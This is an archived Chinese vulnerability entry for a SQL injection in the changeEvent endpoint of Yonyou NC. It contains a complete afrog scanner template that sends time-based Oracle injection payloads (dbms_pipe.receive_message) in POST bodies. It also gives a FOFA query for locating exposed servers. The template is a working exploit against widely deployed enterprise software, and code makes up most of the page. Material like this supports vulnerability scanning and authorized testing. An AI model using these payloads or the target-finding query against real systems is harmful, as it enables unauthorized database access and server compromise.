---
title: 'yongyou-nc-changeevent-sqli: 用友NC changeEvent SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-nc-changeevent-sqli.yaml
biupoc_url: https://poc.biu.life/ti/u7Fn7tbgAUBGDRaw3Qs5DLAte9goi0uaFq8iW7E4F6epFxr0Z4lkHuzIa-8fQm_L3_pxG2d2NNYLaYcvL8RbslzPaQyiUWpBlV8HjIOBN9xc69FO
references:
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-changeEvent-sqli.html
- https://ddpoc.com/DVB-2025-9378.html
- https://cn-sec.com/archives/4524937.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/record/202506/page/2
---

# yongyou-nc-changeevent-sqli: 用友NC changeEvent SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u7Fn7tbgAUBGDRaw3Qs5DLAte9goi0uaFq8iW7E4F6epFxr0Z4lkHuzIa-8fQm_L3_pxG2d2NNYLaYcvL8RbslzPaQyiUWpBlV8HjIOBN9xc69FO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友NC oacoSchedulerEvents/changeEvent 接⼝处存在SQL注入漏洞，未授权的攻击者可以通过此漏洞获取数据库权限，进 ⼀步利⽤可导致服务器失陷。fofa：icon_hash="1085941792" || app="用友-UFIDA-NC"

## PoC

```yaml
id: yongyou-nc-changeevent-sqli

info:
  name: 用友NC changeEvent SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    用友NC oacoSchedulerEvents/changeEvent 接⼝处存在SQL注入漏洞，未授权的攻击者可以通过此漏洞获取数据库权限，进 ⼀步利⽤可导致服务器失陷。
    fofa：icon_hash="1085941792" || app="用友-UFIDA-NC"
  reference:
    - https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-changeEvent-sqli.html
  tags: yongyou,nc,sqli
  created: 2025/08/27

rules:
  r0:
    request:
      method: POST
      path: /portal/pt/oacoSchedulerEvents/changeEvent?pageId=login
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        event_id=1'AND 1=dbms_pipe.receive_message('RDS',5)--+#+&startDate=2025-05-07 12:12:12&startDate_old=2025-05-06 12:12:12
    expression: |
      response.status == 500 && response.latency <= 7000 &&  response.latency >= 5000

  r1:
    request:
      method: POST
      path: /portal/pt/oacoSchedulerEvents/changeEvent?pageId=login
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        event_id=1'AND 1=dbms_pipe.receive_message('RDS',10)--+#+&startDate=2025-05-07 12:12:12&startDate_old=2025-05-06 12:12:12
    expression: |
      response.status == 500 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yongyou-nc-changeevent-sqli-用友nc-changeevent-sql注入漏洞.yaml`](../../pocs/2025/2025_yongyou-nc-changeevent-sqli-用友nc-changeevent-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-nc-changeevent-sqli.yaml
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-changeEvent-sqli.html
- https://ddpoc.com/DVB-2025-9378.html
- https://cn-sec.com/archives/4524937.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mrxn.net/record/202506/page/2
